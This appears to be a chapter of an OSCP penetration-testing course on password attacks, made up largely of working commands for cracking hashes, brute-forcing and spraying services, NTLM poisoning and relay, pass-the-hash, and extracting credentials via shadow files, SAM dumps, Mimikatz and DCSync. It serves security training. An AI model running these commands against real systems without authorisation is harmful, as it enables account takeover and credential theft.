# 14 — Password Attacks

> Credentials are the keys to the kingdom. Cracking hashes, brute-forcing services, capturing and relaying authentication — these skills are used on almost every OSCP machine.

---

## Learning Objectives

- Identify and crack password hashes using Hashcat and John the Ripper
- Brute-force network services with Hydra and CrackMapExec
- Capture and relay NTLM authentication with Responder and ntlmrelayx
- Extract credentials from memory, files, and registries
- Understand credential storage mechanisms on Linux and Windows

---

## 14.1 — Password Storage & Hash Identification

### Linux Password Hashes

```bash
# /etc/shadow format
# username:$id$salt$hash:lastchanged:min:max:warn:inactive:expire

# Hash type identification by $id$
$1$    = MD5         (insecure — fast to crack)
$2a$   = Blowfish/bcrypt
$5$    = SHA-256
$6$    = SHA-512     (modern Linux default)
$y$    = yescrypt    (newest — Debian 12+, Ubuntu 22.04+)
```

### Windows Password Hashes

```
# SAM database (local accounts)
# Format: username:RID:LM_HASH:NTLM_HASH:::
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::

# LM hash: aad3b435b51404ee... = empty (LM disabled — modern Windows)
# NTLM hash: the important one — MD4 of UTF-16LE password
```

### Hash Identification Tools

```bash
# hashid
hashid '$6$rounds=5000$salt$hash'
# Output: [+] SHA-512 Crypt

# hash-identifier
hash-identifier
# Paste hash → identifies type

# hashcat --identify (built-in)
hashcat --identify hash.txt

# Common Hashcat modes
# 0     = MD5
# 100   = SHA1
# 1000  = NTLM
# 1800  = SHA-512 (Unix)
# 3200  = bcrypt
# 5600  = NTLMv2 (NetNTLMv2)
# 13100 = Kerberoast (TGS-REP)
# 18200 = AS-REP Roast
```

---

## 14.2 — Hash Cracking

### Hashcat (GPU-Accelerated)

```bash
# Basic dictionary attack
hashcat -m 1000 ntlm_hashes.txt /usr/share/wordlists/rockyou.txt

# With rules (most effective)
hashcat -m 1000 ntlm_hashes.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# Brute force — all 8-char passwords
hashcat -m 1000 ntlm_hashes.txt -a 3 ?a?a?a?a?a?a?a?a

# Mask attack — known pattern (Company + 4 digits + special)
hashcat -m 1000 ntlm_hashes.txt -a 3 'Company?d?d?d?d?s'

# Show cracked results
hashcat -m 1000 ntlm_hashes.txt --show

# Hashcat mask reference
# ?l = lowercase   ?u = uppercase   ?d = digit
# ?s = special      ?a = all         ?b = binary
```

### John the Ripper

```bash
# Auto-detect hash type
john hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt

# Specify format
john --format=raw-md5 hashes.txt --wordlist=rockyou.txt
john --format=NT hashes.txt --wordlist=rockyou.txt

# With rules
john hashes.txt --wordlist=rockyou.txt --rules=best64

# Show cracked
john --show hashes.txt

# Crack /etc/shadow
unshadow /etc/passwd /etc/shadow > unshadowed.txt
john unshadowed.txt --wordlist=rockyou.txt

# Crack SSH keys
ssh2john id_rsa > id_rsa.hash
john id_rsa.hash --wordlist=rockyou.txt

# Crack ZIP files
zip2john protected.zip > zip.hash
john zip.hash --wordlist=rockyou.txt

# Crack KeePass databases
keepass2john Database.kdbx > keepass.hash
john keepass.hash --wordlist=rockyou.txt
```

### Custom Wordlists

```bash
# CeWL — scrape website for words
cewl http://target -m 6 -w custom_wordlist.txt
cewl http://target -m 6 --with-numbers -w custom_wordlist.txt

# Username-based mutations
cat usernames.txt | while read user; do
    echo "${user}"
    echo "${user}123"
    echo "${user}2024"
    echo "${user}!"
    echo "${user}@123"
    echo "$(echo $user | sed 's/./\U&/')"    # Capitalise first letter
done > user_passwords.txt

# Hashcat rule file for corporate passwords
# Company name + digits + special char
echo 'Company' > base.txt
hashcat base.txt -r /usr/share/hashcat/rules/best64.rule --stdout > expanded.txt
```

---

## 14.3 — Online Brute Forcing

### Hydra

```bash
# SSH brute force
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://target -t 4

# FTP brute force
hydra -L users.txt -P passwords.txt ftp://target

# HTTP Basic Auth
hydra -l admin -P passwords.txt target http-get /admin

# HTTP POST form login
hydra -l admin -P passwords.txt target http-post-form \
    "/login:username=^USER^&password=^PASS^:Invalid credentials" -t 10

# RDP brute force
hydra -l administrator -P passwords.txt rdp://target -t 1

# SMB brute force
hydra -L users.txt -P passwords.txt smb://target

# MySQL
hydra -l root -P passwords.txt mysql://target
```

### CrackMapExec / NetExec

```bash
# SMB password spraying (one password against many users)
crackmapexec smb target -u users.txt -p 'Welcome1!' --continue-on-success

# Test credentials
crackmapexec smb target -u administrator -p 'Password123'

# WinRM
crackmapexec winrm target -u admin -p 'Password123'

# Pass-the-Hash
crackmapexec smb target -u administrator -H 'NTLM_HASH_HERE'
```

---

## 14.4 — NTLM Capture & Relay

### Responder (Capture NTLM Hashes)

```bash
# Start Responder — poisons LLMNR, NBT-NS, mDNS
sudo responder -I eth0 -dwv

# Wait for authentication attempts...
# Captured hashes appear in /usr/share/responder/logs/

# Crack captured NTLMv2 hashes
hashcat -m 5600 captured_hashes.txt /usr/share/wordlists/rockyou.txt
```

### NTLM Relay (When Cracking Is Too Slow)

```bash
# 1. Disable HTTP and SMB in Responder (so ntlmrelayx can use those ports)
sudo nano /usr/share/responder/Responder.conf
# Set: HTTP = Off, SMB = Off

# 2. Start Responder
sudo responder -I eth0 -dwv

# 3. Start ntlmrelayx — relay to targets without SMB signing
impacket-ntlmrelayx -tf targets.txt -smb2support

# 4. When an admin authenticates, their credentials are relayed
# → Dumps SAM hashes from the target
# → Or execute commands: -c "whoami"
```

---

## 14.5 — Credential Extraction

### Linux

```bash
# Read shadow file (needs root or readable shadow)
cat /etc/shadow

# Search for passwords in files
grep -rn "password\|passwd\|pwd\|secret\|credential" /home/ /var/ /opt/ /etc/ 2>/dev/null
find / -name "*.conf" -o -name "*.cfg" -o -name "*.ini" -o -name "*.txt" -o -name "*.log" 2>/dev/null | xargs grep -l "pass" 2>/dev/null

# Check bash history
cat /home/*/.bash_history 2>/dev/null
cat /root/.bash_history

# SSH private keys
find / -name "id_rsa" -o -name "id_ecdsa" -o -name "id_ed25519" 2>/dev/null

# Database credentials in config files
cat /var/www/html/wp-config.php 2>/dev/null      # WordPress
cat /var/www/html/.env 2>/dev/null                 # Laravel/generic
```

### Windows

```powershell
# SAM + SYSTEM hive dump (needs SYSTEM/Admin)
reg save HKLM\SAM C:\Temp\sam
reg save HKLM\SYSTEM C:\Temp\system
# Transfer to attacker, then:
impacket-secretsdump -sam sam -system system LOCAL

# Mimikatz (on target)
mimikatz.exe
privilege::debug
sekurlsa::logonpasswords        # Dump all logged-on user credentials
lsadump::sam                    # Dump local SAM
lsadump::dcsync /user:Administrator    # DCSync (needs Domain Admin)

# Stored credentials
cmdkey /list
runas /savecred /user:admin cmd.exe

# DPAPI — decrypt saved browser/Windows passwords
mimikatz dpapi::cred /in:C:\Users\user\AppData\...

# WiFi passwords
netsh wlan show profile name="SSID" key=clear

# Unattend / sysprep files (often contain cleartext passwords)
findstr /si "password" C:\Windows\Panther\unattend.xml
findstr /si "password" C:\Windows\system32\sysprep\*
```

---

## Examples

| File | Description |
|------|-------------|
| [hash-cracking-reference.md](examples/hash-cracking-reference.md) | Hashcat and John mode reference for all common hash types |

---

**Next → [15 - Linux Privilege Escalation](../15-linux-privilege-escalation/README.md)**
